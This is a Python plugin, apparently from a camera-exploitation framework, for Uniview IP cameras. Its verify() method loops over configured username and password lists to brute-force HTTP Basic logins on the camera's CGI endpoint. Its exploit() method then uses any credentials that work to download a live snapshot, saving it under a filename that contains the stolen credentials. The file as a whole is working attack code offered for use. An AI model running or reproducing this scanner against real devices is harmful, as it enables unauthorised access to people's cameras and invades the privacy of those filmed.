"""Uniview Camera Weak Password Detection"""
import requests
from requests.auth import HTTPBasicAuth

from loguru import logger

from .base import POCTemplate


class UniviewWeakPassword(POCTemplate):

    def __init__(self, config):
        super().__init__(config)
        self.name = self.get_file_name(__file__)
        self.product = config.product['uniview']
        self.product_version = ''
        self.ref = ""
        self.level = POCTemplate.level.medium
        self.desc = """
        Uniview IP camera with default/weak credentials.
        """

    def verify(self, ip, port=80):
        for user in self.config.users:
            for password in self.config.passwords:
                try:
                    # Uniview ONVIF endpoint
                    r = self.session.get(
                        url=f"http://{ip}:{port}/cgi-bin/main.cgi",
                        params={"cmd": "get_state", "type": "user"},
                        auth=HTTPBasicAuth(user, password),
                        timeout=self.config.timeout,
                        verify=False
                    )
                    if r.status_code == 200 and ('admin' in r.text.lower() or 'user' in r.text.lower()):
                        return ip, str(port), self.product, str(user), str(password), self.name

                    # Try alternative Uniview-specific endpoint
                    r2 = self.session.get(
                        url=f"http://{ip}:{port}/cgi-bin/main.cgi",
                        params={"cmd": "get_state", "type": "system"},
                        auth=HTTPBasicAuth(user, password),
                        timeout=self.config.timeout,
                        verify=False
                    )
                    if r2.status_code == 200 and ('uniview' in r2.text.lower() or 'model' in r2.text.lower()):
                        return ip, str(port), self.product, str(user), str(password), self.name

                except Exception as e:
                    logger.error(e)
        return None

    def exploit(self, results):
        ip, port, product, user, password, vul = results
        # Uniview snapshot
        url = f"http://{ip}:{port}/cgi-bin/snapshot.cgi"
        img_file_name = f"{ip}-{port}-uniview-{user}-{password}.jpg"
        return self._snapshot(url, img_file_name, auth=HTTPBasicAuth(user, password))


POCTemplate.register_poc(UniviewWeakPassword)
